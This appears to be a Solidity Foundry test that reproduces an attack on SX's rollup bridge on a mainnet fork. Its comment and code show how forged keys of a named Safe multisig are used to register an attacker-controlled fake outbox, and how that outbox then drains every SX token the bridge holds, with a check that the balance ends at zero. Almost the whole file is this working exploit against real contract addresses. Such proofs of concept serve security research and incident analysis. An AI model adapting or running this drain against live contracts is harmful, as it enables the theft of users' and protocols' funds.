// SPDX-License-Identifier: MIT
pragma solidity ^0.8.4;
// Three forged keys of Safe 0xa4c325e25215c1fb2405eb28d81d2dfdbfc8d24c put an outbox of the attacker's on SX's rollup bridge, and the bridge pays him all the SX it holds. Mainnet fork, block 26,740,000.
import "./Rollups.t.sol";
contract SX is Rollups {
    function test_sx() public {
        address s = 0xa4C325e25215C1fB2405EB28d81d2dFdbfC8D24C; address ue = 0x44Ec40D86b4643Bd5110ED07BE188F8473Ad2d3a; address br = 0xa104C0426e95a5538e89131DbB4163d230C35f86; address t = 0xbe9F61555F50DD6167f2772e9CF7519790d96624; Fake f = new Fake();
        order(s, ue, abi.encodeWithSignature("executeCall(address,bytes)", br, abi.encodeWithSignature("setOutbox(address,bool)", address(f), true))); uint256 b0 = b(t, br); uint256 m0 = b(t, ME); vm.prank(ME); (bool ok, bytes memory r) = address(f).call(abi.encodeCall(Fake.go, (address(1), br, abi.encodeWithSignature("executeCall(address,uint256,bytes)", ME, b0, "")))); said("SX", ok && b(t, br) == 0, t, br, b0, m0, r); }
}
